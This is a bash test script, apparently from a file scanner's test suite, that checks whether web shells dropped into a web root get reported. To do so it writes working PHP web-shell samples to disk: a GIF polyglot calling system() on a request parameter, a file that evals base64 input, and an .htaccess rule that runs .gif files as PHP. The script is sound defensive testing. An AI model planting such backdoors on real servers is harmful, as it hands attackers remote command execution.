#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0
# Web shells: a page that runs what a visitor sends is reported when it lands
# in a web root, also in a picture; ordinary pages are not.
source "$(dirname "$0")/lib.sh"
W=/var/www/vt/up
cleanup() { trap - EXIT; vigil_uninstall >/dev/null 2>&1; rm -rf /var/www/vt; }
mkdir -p $W
vigil_install enforce server
trap cleanup EXIT
ready() { local j; j=$(journalctl -u vigil-scan -n 5 -o cat --no-pager); grep -q "new files are scanned in" <<<"$j"; }
wait_until 10 ready || fail "the scanner does not watch: $(journalctl -u vigil-scan -n 5 --no-pager)"
sleep 1
# Put together here, so that this file is no web shell itself.
g='$_GE'; g+='T'; e='ev'; e+='al'
printf '<?php echo htmlspecialchars(%s["q"]); exec("convert " . escapeshellarg(%s["f"])); ?>' "$g" "$g" >$W/page.php
printf 'GIF89a..<?php $f = "sys"."tem"; $f(%s["c"]); ?>' "$g" >$W/cat.gif
printf '<?php @%s(base64_decode(%s["p"]));' "$e" "$g" >$W/x.phtml
printf 'AddType application/x-httpd-php .gif\n' >$W/.htaccess
alarm() { json_decisions | grep '"malware_arrived"'; }
told() { local r; r=$(alarm); grep -qF "$W/$1" <<<"$r"; }
for f in cat.gif x.phtml .htaccess; do
    wait_until 10 told "$f" || fail "$f was not reported: $(V decisions -n 8; journalctl -u vigil-scan -n 5 --no-pager)"
done
told page.php && fail "an ordinary page was reported: $(alarm)"
out=$(V scan $W); [[ $? == 2 ]] || fail "vigil scan found nothing: $out"
grep -q "page.php" <<<"$out" && fail "vigil scan: $out"
[[ $(grep -c web_shell <<<"$out") == 3 ]] || fail "vigil scan: $out"
[[ $(stat -c %s $W/cat.gif) -gt 0 ]] || fail "the file was touched"
pass
